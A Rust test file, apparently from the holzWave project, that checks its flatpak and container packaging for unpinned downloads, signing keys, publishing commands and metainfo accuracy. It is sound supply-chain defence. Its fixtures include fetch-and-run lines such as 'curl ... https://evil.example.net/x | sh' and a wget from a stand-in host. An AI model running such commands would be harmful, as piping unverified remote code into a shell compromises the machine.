/// The lines of the manifest item (a `- ` entry of a list) that holds the `url:` line of `url`, or none when the text has no
/// such line. The item starts at the nearest `- ` line that is indented less than the url line, and runs to the next
/// non-empty, non-comment line that is not indented deeper than that start.
fn manifest_item_of(url: &str, text: &str) -> Option<Vec<String>> {
    let lines: Vec<&str> = text.lines().collect();
    let indent = |line: &str| line.len() - line.trim_start().len();
    let at = lines.iter().position(|l| l.trim().trim_start_matches("- ") == format!("url: {url}"))?;
    let start = (0..=at).rev().find(|&i| lines[i].trim().starts_with("- ") && (i == at || indent(lines[i]) < indent(lines[at])))?;
    let depth = indent(lines[start]);
    let mut item = vec![lines[start].to_owned()];
    for next in &lines[start + 1..] {
        let t = next.trim();
        if t.is_empty() || t.starts_with('#') {
            continue;
        }
        if indent(next) <= depth {
            break;
        }
        item.push((*next).to_owned());
    }
    Some(item)
}

/// Whether the manifest item of `url` in `text` has a `sha256:` of 64 lower-case hex digits.
fn item_is_pinned_by_sha256(url: &str, text: &str) -> bool {
    manifest_item_of(url, text).is_some_and(|item| {
        item.iter().any(|l| {
            l.trim().trim_start_matches("- ").strip_prefix("sha256:").is_some_and(|v| {
                let v = v.trim();
                v.len() == 64 && v.chars().all(|c| matches!(c, '0'..='9' | 'a'..='f'))
            })
        })
    })
}

/// Whether `url` in a file with this `text` is allowed. The rustup-init address counts only when the same file pins the
/// rustup version (`ARG RUSTUP_VERSION=` with a plain x.y.z), brings in `packaging/toolchain/pin.txt` and checks the download
/// against a sha256 with `sha256sum -c`. A
/// file of the engine release folder of the pin, and a Rust compiler archive of the official release folder (`.tar.xz`), count
/// only as an item of a manifest that has a 64-hex `sha256:` of its own.
fn allowed_source(url: &str, text: &str) -> bool {
    if url.starts_with("https://ziglang.org/download/") || url == "https://holzcloud.ch/holzwave" {
        return true;
    }
    let engine_file = url.strip_prefix(&engine_release_folder()).is_some_and(|name| !name.is_empty() && !name.contains('/'));
    let rust_archive = url.strip_prefix(RUST_RELEASE_FOLDER).is_some_and(|name| name.ends_with(".tar.xz") && !name.contains('/'));
    if engine_file || rust_archive {
        return item_is_pinned_by_sha256(url, text);
    }
    if url != RUSTUP_INIT_URL {
        return false;
    }
    let pinned = text.lines().any(|l| {
        l.trim().strip_prefix("ARG RUSTUP_VERSION=").is_some_and(|v| {
            let parts: Vec<&str> = v.split('.').collect();
            parts.len() == 3 && parts.iter().all(|p| !p.is_empty() && p.chars().all(|c| c.is_ascii_digit()))
        })
    });
    pinned && text.contains("COPY packaging/toolchain/pin.txt ") && text.contains("sha256sum -c")
}

/// Whether `file` is a JSON file below `packaging/flatpak/generated/` whose `text` is an array in which every entry is either a
/// fetch that is pinned by content, or text that fetches nothing. A fetch has a `url` and carries a sha256 (64 lower-case hex
/// digits), a sha512 (128) or, for a git source, a 40-character commit. An `inline` entry (a file the tool writes: the checksum
/// files cargo wants, the vendoring configuration, the npm cache index) has no `url`, and a `script` or `shell` entry (copy
/// commands) has none either and its commands do not run `curl` or `wget` and name no address. Such a file is the output of the
/// source tool (`scripts/flatpak-generate-sources.sh`): its `url` fields are fetches, and each is pinned by content, so none of
/// them needs to be listed by host. An entry without a pin, a pin of another length, an entry that
/// fetches by another way, or a file that is not such an array fails. The rule is by context (the folder, the file kind and the
/// pins), never by host.
fn generated_sources_are_pinned(file: &Path, text: &str) -> bool {
    let hex = |value: Option<&Value>, length: usize| {
        value.and_then(Value::as_str).is_some_and(|v| v.len() == length && v.chars().all(|c| matches!(c, '0'..='9' | 'a'..='f')))
    };
    let in_generated_folder = file.starts_with(packaging().join("flatpak").join("generated")) && file.extension().is_some_and(|e| e == "json");
    let Ok(Value::Array(entries)) = serde_json::from_str::<Value>(text) else {
        return false;
    };
    let fetches_nothing = |entry: &Value| match entry.get("type").and_then(Value::as_str) {
        Some("inline") => entry.get("url").is_none() && entry.get("commands").is_none(),
        Some("script" | "shell") => {
            let commands = entry.get("commands").and_then(Value::as_array);
            entry.get("url").is_none()
                && commands.is_some_and(|c| {
                    c.iter().all(|command| {
                        let command = command.as_str().unwrap_or("://");
                        !command.contains("://")
                            && !command.split(|ch: char| !(ch.is_ascii_alphanumeric() || ch == '_' || ch == '-')).any(|w| matches!(w, "curl" | "wget"))
                    })
                })
        }
        _ => false,
    };
    let pinned_fetch = |entry: &Value| {
        entry.get("url").is_some() && (hex(entry.get("sha256"), 64) || hex(entry.get("sha512"), 128) || hex(entry.get("commit"), 40))
    };
    in_generated_folder && !entries.is_empty() && entries.iter().all(|entry| pinned_fetch(entry) || fetches_nothing(entry))
}

/// The addresses of the `git` sources of a manifest that are pinned by a full commit: a `- type: git` item whose fields hold a
/// `url:` and a `commit:` of 40 lower-case hex digits and no `branch:` or `tag:`. A git source pinned in this way is fetched by
/// content, as a hashed archive is. The scan is by the shape of the item, never by host.
fn pinned_git_sources(text: &str) -> Vec<String> {
    let lines: Vec<&str> = text.lines().collect();
    let indent = |line: &str| line.len() - line.trim_start().len();
    let mut found = Vec::new();
    for (at, line) in lines.iter().enumerate() {
        if line.trim() != "- type: git" {
            continue;
        }
        let (mut url, mut commit, mut floating) = (None, None, false);
        for next in &lines[at + 1..] {
            let t = next.trim();
            if t.is_empty() || t.starts_with('#') {
                continue;
            }
            if indent(next) <= indent(line) {
                break;
            }
            if let Some(value) = t.strip_prefix("url:") {
                url = Some(value.trim().to_owned());
            } else if let Some(value) = t.strip_prefix("commit:") {
                commit = Some(value.trim().to_owned());
            } else if t.starts_with("branch:") || t.starts_with("tag:") {
                floating = true;
            }
        }
        let full = commit.as_deref().is_some_and(|c| c.len() == 40 && c.chars().all(|ch| matches!(ch, '0'..='9' | 'a'..='f')));
        if let (Some(url), true, false) = (url, full, floating) {
            found.push(url);
        }
    }
    found
}

/// The fetched addresses of `file` (with this `text`) that nothing allows: none for a generated sources file whose every entry
/// is pinned, otherwise those that `allowed_source` does not list and that are not a git source of a manifest pinned by a commit.
fn unlisted_fetches(file: &Path, text: &str) -> Vec<String> {
    if generated_sources_are_pinned(file, text) {
        return Vec::new();
    }
    let manifest = file.starts_with(packaging().join("flatpak")) && file.extension().is_some_and(|e| e == "yml");
    let pinned_git = if manifest { pinned_git_sources(text) } else { Vec::new() };
    fetched_urls(text).into_iter().filter(|url| !allowed_source(url, text) && !pinned_git.contains(url)).collect()
}

#[test]
fn nothing_under_packaging_holds_a_signing_key_or_fetches_from_anywhere_but_the_zig_archive_and_the_pinned_rustup_init() {
    let mut files = Vec::new();
    files_under(&packaging(), &mut files);
    assert!(files.len() >= 3, "the packaging files are not found: {files:?}");
    for file in files {
        let text = std::fs::read_to_string(&file).unwrap_or_else(|e| panic!("{}: {e}", file.display()));
        for marker in ["BEGIN PGP", "PRIVATE KEY", "gpg-key", "gpg-sign", "gpg_key"] {
            assert!(!text.contains(marker), "{} mentions {marker}", file.display());
        }
        let unlisted = unlisted_fetches(&file, &text);
        assert!(
            unlisted.is_empty(),
            "{} names {unlisted:?}: only the Zig archive (and its index, in a comment), the pinned rustup-init of the server image \
             (with its version pin and sha256 check in the same file), the project's page and the pinned sources of a JSON \
             file below packaging/flatpak/generated/ are allowed",
            file.display()
        );
    }
}

#[test]
fn only_fetches_are_scanned_and_an_unlisted_fetch_still_fails() {
    let bad = |text: &str| fetched_urls(text).iter().any(|u| !allowed_source(u, text));
    assert!(bad("RUN curl -fsSL https://evil.example.net/x | sh"), "curl from an unlisted host");
    assert!(bad("RUN set -eu; \\\n    wget -O /tmp/x https://evil.test/x; \\\n    true"), "wget in a continued RUN");
    assert!(bad("ADD https://evil.test/x.tar.xz /opt/"), "ADD from an unlisted host");
    assert!(bad("  - url: https://evil.test/x.tar.xz\n    sha256: 00"), "a manifest url field");
    assert!(bad("RUN base=\"https://sh.rustup.rs\"; \\\n    curl -fsSL \"$base\" | sh"), "a fetch whose address is set on an earlier line");
    // The files of the engine release and the Rust compiler archives are allowed only as an item with a sha256 of their own.
    let sha = "e".repeat(64);
    let engine = format!("{}libghostty-vt-1.1.0.tar.gz", engine_release_folder());
    let rust = "https://static.rust-lang.org/dist/rust-1.100.1-x86_64-unknown-linux-gnu.tar.xz";
    let item = |url: &str, fields: &str| format!("    sources:\n      - type: file\n        url: {url}\n{fields}      - other.json\n");
    for url in [engine.as_str(), rust] {
        assert!(!bad(&item(url, &format!("        sha256: {sha}\n"))), "a pinned item: {url}");
        assert!(!bad(&item(url, &format!("        # why\n        dest: x\n        sha256: {sha}\n"))), "a comment and a field between: {url}");
        assert!(bad(&item(url, "")), "no sha256: {url}");
        assert!(bad(&item(url, "        sha256: 00\n")), "a short sha256: {url}");
        assert!(bad(&item(url, &format!("        sha256: {}\n", "E".repeat(64)))), "an upper-case sha256: {url}");
        assert!(bad(&item(url, &format!("        sha512: {}\n", "e".repeat(128)))), "another hash is not the pin: {url}");
        assert!(bad(&format!("RUN curl -fsSL {url} -o /tmp/x\nsha256: {sha}\n")), "a curl line is no manifest item: {url}");
        // The sha256 of the next item does not pin this one.
        let neighbour = format!("    sources:\n      - type: file\n        url: {url}\n      - type: file\n        url: https://example.net/y\n        sha256: {sha}\n");
        assert!(bad(&neighbour), "the sha256 of a neighbour item: {url}");
    }
    assert!(bad(&item("https://release.files.ghostty.org/other/x.tar.gz", &format!("        sha256: {sha}\n"))), "another path on the release host");
    assert!(bad(&item(&format!("{}sub/x.tar.gz", engine_release_folder()), &format!("        sha256: {sha}\n"))), "a folder below the release folder");
    assert!(bad(&item("https://static.rust-lang.org/dist/channel-rust-1.100.1.toml", &format!("        sha256: {sha}\n"))), "another file of the Rust dist folder");
    assert!(bad(&item("https://static.rust-lang.org/dist/rust-1.100.1-x86_64-unknown-linux-gnu.tar.gz", &format!("        sha256: {sha}\n"))), "not a .tar.xz archive");
    assert!(bad(&item("https://static.rust-lang.org/rustup/dist/x/rustup-init", &format!("        sha256: {sha}\n"))), "another path on the Rust host");
    assert!(bad(&item("https://example.net/libghostty-vt-1.1.0.tar.gz", &format!("        sha256: {sha}\n"))), "the file name on another host");
    // The metadata and example values of the packaging are not fetches.
    for text in [
        "LABEL org.opencontainers.image.source=\"https://github.com/holzcloud/holzWave\" \\\n      a=b",
        "home: https://github.com/holzcloud/holzWave\nsources:\n  - https://github.com/holzcloud/holzWave",
        "{\n  \"public_url\": \"https://holzwave.example.net\"\n}",
        "  issuer: https://idp.example.net",
        "# curl https://evil.test/x is only a comment",
        "{ \"$schema\": \"http://json-schema.org/draft-07/schema#\", \"pattern\": \"^https://[^/\\\\s]+$\" }",
    ] {
        assert!(!bad(text), "not a fetch: {text}");
    }
}

#[test]
fn a_url_in_a_generated_sources_file_is_allowed_only_when_every_entry_is_pinned() {
    let sha = "a".repeat(64);
    let commit = "b".repeat(40);
    let generated = packaging().join("flatpak/generated/cargo-sources.json");
    let archive = |extra: &str| format!("{{\"type\": \"archive\", \"url\": \"https://example.net/x.tar.gz\"{extra}}}");
    let pinned_archive = archive(&format!(", \"sha256\": \"{sha}\""));
    let pinned_git = format!("{{\"type\": \"git\", \"url\": \"https://example.net/x.git\", \"commit\": \"{commit}\"}}");
    // Pinned archives and pinned git sources pass, whatever the host: the pin is the check.
    assert!(generated_sources_are_pinned(&generated, &format!("[{pinned_archive}, {pinned_git}]")), "pinned entries");
    // One entry without a pin fails the whole file, so does a pin of the wrong shape.
    assert!(!generated_sources_are_pinned(&generated, &format!("[{pinned_archive}, {}]", archive(""))), "an unpinned entry");
    assert!(!generated_sources_are_pinned(&generated, &format!("[{}]", archive(", \"sha256\": \"abc123\""))), "a short sha256");
    assert!(!generated_sources_are_pinned(&generated, &format!("[{}]", archive(&format!(", \"sha256\": \"{}\"", "A".repeat(64))))), "an upper-case sha256");
    let branch = "{\"type\": \"git\", \"url\": \"https://example.net/x.git\", \"branch\": \"main\"}";
    assert!(!generated_sources_are_pinned(&generated, &format!("[{branch}]")), "a git source on a branch");
    let short_commit = "{\"type\": \"git\", \"url\": \"https://example.net/x.git\", \"commit\": \"deadbee\"}";
    assert!(!generated_sources_are_pinned(&generated, &format!("[{short_commit}]")), "a short commit");
    // The tools of the Cargo and npm sources write more than downloads: text files and copy commands. Those fetch nothing, so they
    // pass; a sha512 pins a download too (npm's own hash); a command that fetches, or an entry of another kind, does not pass.
    let inline = "{\"type\": \"inline\", \"contents\": \"[source.crates-io]\", \"dest\": \"cargo\", \"dest-filename\": \"config\"}";
    let copy = "{\"type\": \"shell\", \"commands\": [\"cp -r a b\"]}";
    let sha512 = "c".repeat(128);
    let npm_file = format!("{{\"type\": \"file\", \"url\": \"https://example.net/x.tgz\", \"sha512\": \"{sha512}\"}}");
    assert!(generated_sources_are_pinned(&generated, &format!("[{pinned_archive}, {inline}, {copy}, {npm_file}]")), "downloads, text and copy commands");
    let curl = "{\"type\": \"shell\", \"commands\": [\"curl -O https://evil.test/x\"]}";
    let curl_no_address = "{\"type\": \"shell\", \"commands\": [\"sh -c 'curl $X'\"]}";
    let address = "{\"type\": \"script\", \"commands\": [\"echo https://evil.test/x\"]}";
    let shell_with_url = "{\"type\": \"shell\", \"url\": \"https://evil.test/x\", \"commands\": [\"true\"]}";
    let inline_with_url = "{\"type\": \"inline\", \"url\": \"https://evil.test/x\", \"contents\": \"x\"}";
    let unknown_kind = "{\"type\": \"extra-data\", \"filename\": \"x\"}";
    let short_sha512 = "{\"type\": \"file\", \"url\": \"https://example.net/x.tgz\", \"sha512\": \"abc\"}";
    for (what, entry) in [
        ("a shell entry that runs curl", curl),
        ("a shell entry that runs curl with no address", curl_no_address),
        ("a script entry that names an address", address),
        ("a shell entry with a url", shell_with_url),
        ("an inline entry with a url", inline_with_url),
        ("an entry of an unknown kind", unknown_kind),
        ("a short sha512", short_sha512),
    ] {
        assert!(!generated_sources_are_pinned(&generated, &format!("[{pinned_archive}, {entry}]")), "{what}");
    }
    // Not a list of entries, no entry, or invalid JSON: nothing is allowed.
    assert!(!generated_sources_are_pinned(&generated, "[]"), "an empty list");
    assert!(!generated_sources_are_pinned(&generated, &pinned_archive), "an object instead of a list");
    assert!(!generated_sources_are_pinned(&generated, "[{\"url\": "), "invalid JSON");
    // The rule is by context: the same pinned text elsewhere under packaging, or in a file that is not JSON, gets no pass.
    let elsewhere = packaging().join("flatpak/cargo-sources.json");
    assert!(!generated_sources_are_pinned(&elsewhere, &format!("[{pinned_archive}]")), "a pinned file outside generated/");
    let not_json = packaging().join("flatpak/generated/cargo-sources.txt");
    assert!(!generated_sources_are_pinned(&not_json, &format!("[{pinned_archive}]")), "a pinned file that is not JSON");
    // The scan itself, on a file as the tool writes it (one field per line): a pinned file has no unlisted fetch, an unpinned
    // entry puts every address of the file back under the host rules, and the same pinned text elsewhere is not excused.
    let pretty = |entries: &[&str]| format!("[\n{}\n]", entries.join(",\n"));
    let pinned_entry = format!("  {{\n    \"type\": \"archive\",\n    \"url\": \"https://example.net/x.tar.gz\",\n    \"sha256\": \"{sha}\"\n  }}");
    let unpinned_entry = "  {\n    \"type\": \"archive\",\n    \"url\": \"https://example.net/y.tar.gz\"\n  }";
    assert!(!fetched_urls(&pretty(&[&pinned_entry])).is_empty(), "the url field of an entry is a fetch");
    assert!(unlisted_fetches(&generated, &pretty(&[&pinned_entry])).is_empty(), "a fully pinned generated file");
    assert!(!unlisted_fetches(&generated, &pretty(&[&pinned_entry, unpinned_entry])).is_empty(), "one unpinned entry fails the scan");
    assert!(!unlisted_fetches(&elsewhere, &pretty(&[&pinned_entry])).is_empty(), "the same file outside generated/ fails the scan");
}

#[test]
fn a_git_source_of_the_manifest_is_allowed_only_when_a_full_commit_pins_it() {
    let manifest = packaging().join("flatpak/ch.holzcloud.holzwave.yml");
    let commit = "d".repeat(40);
    let source = |fields: &str| format!("    sources:\n      - type: git\n        url: https://example.net/x.git\n{fields}      - other.json\n");
    let pinned = source(&format!("        commit: {commit}\n        dest: x\n"));
    assert!(unlisted_fetches(&manifest, &pinned).is_empty(), "a git source pinned by a full commit");
    let with_comment = source(&format!("        # why\n        commit: {commit}\n"));
    assert!(unlisted_fetches(&manifest, &with_comment).is_empty(), "a comment between the fields");
    assert!(!unlisted_fetches(&manifest, &source("        branch: main\n")).is_empty(), "a branch");
    assert!(!unlisted_fetches(&manifest, &source(&format!("        commit: {commit}\n        tag: v1\n"))).is_empty(), "a tag next to the commit");
    assert!(!unlisted_fetches(&manifest, &source("        commit: deadbee\n")).is_empty(), "a short commit");
    assert!(!unlisted_fetches(&manifest, &source(&format!("        commit: {}\n", "D".repeat(40)))).is_empty(), "an upper-case commit");
    assert!(!unlisted_fetches(&manifest, &source("        dest: x\n")).is_empty(), "no commit at all");
    // The commit of another item does not pin this one.
    let neighbour = format!("      - type: git\n        url: https://example.net/x.git\n      - type: git\n        url: https://example.net/y.git\n        commit: {commit}\n");
    assert_eq!(unlisted_fetches(&manifest, &neighbour), ["https://example.net/x.git"], "only the pinned item is excused");
    // The rule is by context: the same text in another kind of file, or outside packaging/flatpak, gets no pass.
    assert!(!unlisted_fetches(&packaging().join("flatpak/x.txt"), &pinned).is_empty(), "not a manifest");
    assert!(!unlisted_fetches(&packaging().join("other/x.yml"), &pinned).is_empty(), "not in packaging/flatpak");
    // An archive with a sha256 is not excused here (the Zig archives are by the host rule), and a curl is not a git source.
    assert!(!unlisted_fetches(&manifest, "      - type: archive\n        url: https://example.net/x.tar.xz\n        sha256: 00\n").is_empty());
}

#[test]
fn the_source_check_rejects_an_unlisted_host_and_an_unpinned_rustup_init() {
    let copy = "COPY packaging/toolchain/pin.txt /tmp/toolchain-pin.txt\n";
    let pinned = format!("ARG RUSTUP_VERSION=1.29.2\n{copy}sha256sum -c -\n");
    assert!(allowed_source(RUSTUP_INIT_URL, &pinned));
    assert!(!allowed_source("https://example.com/rustup-init", &pinned), "an unlisted host");
    assert!(!allowed_source("https://static.rust-lang.org/rustup/dist/x/rustup-init", &pinned), "another path on the same host");
    assert!(!allowed_source("https://sh.rustup.rs", &pinned), "the installer script");
    assert!(!allowed_source(RUSTUP_INIT_URL, &format!("{copy}sha256sum -c -\n")), "no version pin");
    assert!(!allowed_source(RUSTUP_INIT_URL, &format!("ARG RUSTUP_VERSION=stable\n{copy}sha256sum -c -\n")), "a floating version");
    assert!(!allowed_source(RUSTUP_INIT_URL, &format!("ARG RUSTUP_VERSION=1.29.2\n{copy}")), "no checksum check");
    assert!(!allowed_source(RUSTUP_INIT_URL, "ARG RUSTUP_VERSION=1.29.2\nsha256sum -c -\n"), "no pin of the repository");
}

#[test]
fn the_build_script_has_its_modes_and_never_publishes() {
    assert!(SCRIPT.contains("--check"), "the --check mode");
    assert!(SCRIPT.contains("--container-build") && SCRIPT.contains("flatpak-container-build: ok"), "the container build");
    assert!(SCRIPT.contains("flatpak-check: ok"), "the last line of a passed check");
    for validator in ["flatpak-builder", "appstreamcli validate", "desktop-file-validate"] {
        assert!(SCRIPT.contains(validator), "{validator} is not run");
    }
    assert!(SCRIPT.contains("--user --install --force-clean"), "the owner's mode builds and installs for the user");
    // The container build proves the build step had no network: it inspects the log of the holzwave module for any download
    // and prints its own line only when there is none. The script never gives a build the network.
    assert!(SCRIPT.contains("flatpak-container-build: offline"), "the container build's offline line");
    for word in ["Downloading", "Fetching", "Updating crates", "Updating git repository"] {
        assert!(SCRIPT.contains(word), "the container build does not look for {word:?} in the log of the holzwave module");
    }
    assert!(!SCRIPT.contains("--share=network") && !SCRIPT.contains("--network host"), "the script gives a build the network");
    // No publishing, signing, tagging or pushing of any kind.
    for forbidden in ["git push", "git tag", "gh release", "--gpg-sign", "--repo=", "build-bundle", "build-export", "flatpak-builder --export"] {
        assert!(!SCRIPT.contains(forbidden), "the script contains {forbidden}");
    }
}

#[test]
fn the_two_added_permissions_say_why_and_what_they_cost_and_the_host_permission_names_the_setting() {
    // The SSH agent socket: the in-process client reads the agent from SSH_AUTH_SOCK.
    let ssh = comment_above_item(SSH_PERMISSION);
    for word in ["ssh_auth_sock", "agent", "in-process", "cost", "host permission"] {
        assert!(ssh.contains(word), "the comment above {SSH_PERMISSION} does not say {word:?}: {ssh}");
    }
    // The Secret Service: the keychain of the Linux build speaks it on the session bus, and the Secret portal does not cover it.
    let secrets = comment_above_item(SECRETS_PERMISSION);
    for word in ["secret service", "session bus", "keychain", "secret portal", "cost", "host permission"] {
        assert!(secrets.contains(word), "the comment above {SECRETS_PERMISSION} does not say {word:?}: {secrets}");
    }
    // The host permission is still a sandbox escape by design, and now says that a setting decides whether panes use it.
    let host = comment_above_item(HOST_PERMISSION);
    for word in [
        "sandbox escape by design",
        "host",
        "panes start in the sandbox by default",
        "host shell",
        "off by default",
        "never synced",
        "only in a flatpak",
        "integrations",
    ] {
        assert!(host.contains(word), "the comment above {HOST_PERMISSION} does not say {word:?}: {host}");
    }
    // The old statements that every pane runs on the host are gone from the manifest.
    let manifest = squashed(MANIFEST);
    for stale in ["the shells of the panes run on the host", "the shell is not started in the sandbox", "moved out of 0.0.1 (docs/flatpak.md)"] {
        assert!(!manifest.contains(stale), "the manifest still says {stale:?}");
    }
}

#[test]
fn the_description_says_what_is_true_now_and_none_of_the_old_sentences() {
    let text = squashed(description());
    for (what, phrase) in [
        ("it starts with the word beta", "beta"),
        ("panes start in the sandbox by default", "panes start in the sandbox by default"),
        ("the permission to run commands on the host is shipped", "permission to run commands on the host"),
        ("the permission is named", "org.freedesktop.flatpak"),
        ("the person switches it on in settings", "switch it on in settings"),
        ("the setting is off by default", "off by default"),
        ("it is never synced", "never synced"),
        ("a removed permission reads not available", "not available"),
        ("the ssh agent is asked for", "--socket=ssh-auth"),
        ("and why", "the keys in your agent"),
        ("the secret service is asked for", "--talk-name=org.freedesktop.secrets"),
        ("and why", "system keychain"),
        ("the network is asked for", "--share=network"),
        ("the integrations are not available", "integrations"),
        ("what is untested", "have not been tested"),
        ("it was never started on a desktop", "never been started on a linux desktop"),
    ] {
        assert!(text.contains(phrase), "the AppStream description does not say ({what}) {phrase:?}: {text}");
    }
    // `Beta` is the first word of the first paragraph.
    let first = description().split("<p>").nth(1).expect("a first paragraph").trim_start();
    assert!(first.starts_with("Beta"), "the first paragraph does not start with Beta: {first}");
    // The sentences that are no longer true.
    for stale in [
        "the shell therefore runs on the host",
        "local build, not a flathub package",
        "this is a local build",
        "the shells you open run on the host and use the host's network",
    ] {
        assert!(!text.contains(stale), "the AppStream description still says {stale:?}");
    }
}

#[test]
fn the_metainfo_names_the_developer_the_links_the_brand_colours_and_the_releases() {
    let xml = metainfo_elements();
    // The developer is the same string in every channel; its id is the reverse domain of the verified domain.
    assert!(xml.contains("<developer id=\"ch.holzcloud\">"), "the developer id");
    assert!(xml.contains("<name>holzcloud.ch</name>"), "the developer name is holzcloud.ch");
    assert_eq!(xml.matches("<developer ").count(), 1, "one developer element");
    assert!(xml.contains("<url type=\"homepage\">https://holzcloud.ch/holzwave</url>"), "homepage");
    assert!(xml.contains("<url type=\"bugtracker\">https://github.com/holzcloud/holzWave/issues</url>"), "bug tracker");
    assert!(xml.contains("<url type=\"vcs-browser\">https://github.com/holzcloud/holzWave</url>"), "source");
    // Branding: a light and a dark primary colour, each a token of the design spec (a comment names them).
    let rose = "#FF8FB8";
    let rose_deep = "#C23B72";
    assert!(xml.contains(&format!("<color type=\"primary\" scheme_preference=\"light\">{rose}</color>")), "light brand colour");
    assert!(xml.contains(&format!("<color type=\"primary\" scheme_preference=\"dark\">{rose_deep}</color>")), "dark brand colour");
    let design = include_str!("../../../docs/design.md");
    assert!(design.contains(&format!("`{rose}`")) && design.contains(&format!("`{rose_deep}`")), "the colours are tokens of docs/design.md");
    let comments = metainfo_comments();
    // An XML comment cannot hold two hyphens, so the comment writes the token names without their leading pair.
    for word in ["hw-rose", "hw-rose-deep", "listing", "not a ui colour"] {
        assert!(comments.contains(word), "no comment says {word:?} about the brand colours: {comments}");
    }
    assert!(xml.contains("<content_rating type=\"oars-1.1\"/>"), "OARS");
    // Releases: every one has a date and notes; a beta is a development release; none is invented.
    let releases = xml.split("<releases>").nth(1).and_then(|r| r.split("</releases>").next()).expect("releases");
    assert_eq!(releases.matches("<release ").count(), 8, "the eight releases of the project: {releases}");
    for version in ["0.0.3", "0.0.2", "0.0.1", "0.0.1~beta4", "0.0.1~beta3", "0.0.1~beta2", "0.0.1~beta1", "0.0.1~alpha3"] {
        let entry = releases.split(&format!("<release version=\"{version}\"")).nth(1).unwrap_or_else(|| panic!("release {version}"));
        let tag = entry.split('>').next().expect("a tag");
        assert!(tag.contains("date=\"2026-"), "{version} has a date: {tag}");
        assert!(tag.contains("type=\"development\""), "{version} is a pre-release: {tag}");
        assert!(entry.contains("<description>"), "{version} has release notes");
    }
}

/// A release version of the metainfo as something that compares like AppStream sorts these forms: `x.y.z`, or a pre-release
/// `x.y.z~alphaN`, `~betaN` or `~rcN`, which is older than `x.y.z`. `None` for any other form, a hyphen among them.
fn appstream_order(version: &str) -> Option<[u32; 5]> {
    let number = |text: &str| (!text.is_empty() && text.bytes().all(|b| b.is_ascii_digit())).then(|| text.parse::<u32>().ok()).flatten();
    let (core, pre) = match version.split_once('~') {
        Some((core, pre)) => (core, Some(pre)),
        None => (version, None),
    };
    let parts: Vec<u32> = core.split('.').map(number).collect::<Option<_>>()?;
    let [major, minor, patch] = parts[..] else { return None };
    let (stage, count) = match pre {
        None => (4, 0),
        Some(pre) => [("alpha", 1), ("beta", 2), ("rc", 3)].iter().find_map(|(word, stage)| Some((*stage, number(pre.strip_prefix(word)?)?)))?,
    };
    Some([major, minor, patch, stage, count])
}

/// What is wrong with the release versions of the metainfo, given from top to bottom: a form that AppStream would not sort
/// as meant, or a release that is not older than the one above it.
fn release_order_problems(versions: &[String]) -> Vec<String> {
    let mut found: Vec<String> = versions
        .iter()
        .filter(|v| appstream_order(v).is_none())
        .map(|v| format!("{v} is not x.y.z or x.y.z~betaN (a pre-release is written with a tilde, never with a hyphen)"))
        .collect();
    for pair in versions.windows(2) {
        if let (Some(above), Some(below)) = (appstream_order(&pair[0]), appstream_order(&pair[1])) {
            if above <= below {
                found.push(format!("{} stands above {} but is not newer", pair[0], pair[1]));
            }
        }
    }
    found
}

#[test]
fn the_releases_of_the_metainfo_are_newest_first_and_none_has_a_hyphen() {
    let versions: Vec<String> = metainfo_elements()
        .split("<release version=\"")
        .skip(1)
        .map(|rest| rest.split('"').next().unwrap_or("").to_owned())
        .collect();
    assert!(!versions.is_empty(), "no release in the metainfo");
    assert_eq!(release_order_problems(&versions), Vec::<String>::new());
}

#[test]
fn a_release_out_of_order_or_written_with_a_hyphen_is_reported() {
    let problems = |versions: &[&str]| release_order_problems(&versions.iter().map(|v| (*v).to_owned()).collect::<Vec<_>>());
    assert_eq!(problems(&["0.1.0", "0.0.10", "0.0.2", "0.0.2~rc1", "0.0.2~beta10", "0.0.2~beta9", "0.0.2~alpha1", "0.0.1"]), Vec::<String>::new());
    assert!(!problems(&["0.0.1", "0.0.1-beta4"]).is_empty(), "a hyphen");
    assert!(!problems(&["0.0.1~beta4", "0.0.1"]).is_empty(), "the release below its pre-release");
    assert!(!problems(&["0.0.1", "0.0.2"]).is_empty(), "older above newer");
    assert!(!problems(&["0.0.1", "0.0.1"]).is_empty(), "a release twice");
    assert!(!problems(&["0.0.1~nightly1"]).is_empty(), "an unknown word");
}

#[test]
fn the_metainfo_has_no_screenshot_and_no_invented_address_and_says_the_owner_adds_real_ones() {
    let xml = metainfo_elements();
    assert!(!xml.contains("<screenshot"), "an element for a screenshot: none exists, the owner takes them");
    assert!(!xml.contains(".png") && !xml.contains(".jpg") && !xml.contains(".webp"), "an image address");
    let comments = metainfo_comments();
    for word in ["screenshots", "real", "running flatpak", "release tag", "owner"] {
        assert!(comments.contains(word), "the comment block for the screenshots does not say {word:?}: {comments}");
    }
    // Every address in the elements is one that the project owns or that exists in the repository's other pages.
    let allowed = [
        "https://holzcloud.ch/holzwave",
        "https://github.com/holzcloud/holzWave/issues",
        "https://github.com/holzcloud/holzWave",
    ];
    for url in urls_in(&xml) {
        assert!(allowed.contains(&url.as_str()), "an address that nothing in the project backs: {url}");
    }
}

// ---- the page ------------------------------------------------------------------------------------------------------

/// The labels of a private planning tree that must not appear in a public page: a plan id (two digits of a phase, a hyphen, two
/// digits), a threat id and the name of a phase directory. Built from pieces so that this file holds none.
fn planning_labels(text: &str) -> Vec<String> {
    let phases = ["07", "08", "10", "11", "13"];
    let directories = [
        String::from("07-") + "extras",
        String::from("08-") + "native" + "-integrationen",
        String::from("10-") + "politur",
        String::from("11-") + "web",
        String::from("13-") + "verteilung",
    ];
    let chars: Vec<char> = text.chars().collect();
    let mut found = Vec::new();
    for i in 0..chars.len() {
        let at = |pattern: &str| pattern.chars().enumerate().all(|(k, c)| chars.get(i + k) == Some(&c));
        for phase in phases {
            if at(&format!("{phase}-")) {
                let before_ok = i == 0 || !(chars[i - 1].is_alphanumeric() || matches!(chars[i - 1], '-' | '_' | '.'));
                let digits = chars.get(i + 3).is_some_and(char::is_ascii_digit) && chars.get(i + 4).is_some_and(char::is_ascii_digit);
                let after_ok = !chars.get(i + 5).is_some_and(char::is_ascii_digit);
                if before_ok && digits && after_ok {
                    found.push(chars[i..i + 5].iter().collect());
                }
            }
            if at(&format!("T-{phase}-")) && chars.get(i + 5).is_some_and(char::is_ascii_digit) {
                found.push(chars[i..i + 6].iter().collect());
            }
        }
        for directory in &directories {
            if at(directory) {
                found.push(directory.clone());
            }
        }
    }
    found
}

/// True when `text` has a letter that only German uses or a word that only German has: the files of the repository are English.
fn looks_german(text: &str) -> bool {
    let lower = text.to_lowercase();
    lower.chars().any(|c| matches!(c, 'ä' | 'ö' | 'ü' | 'ß'))
        || [" und ", " nicht ", " ist ", " herausgenommen", " bauen lokal"].iter().any(|w| lower.contains(w))
}

#[test]
fn the_label_scan_of_these_tests_sees_ids_and_skips_dates() {
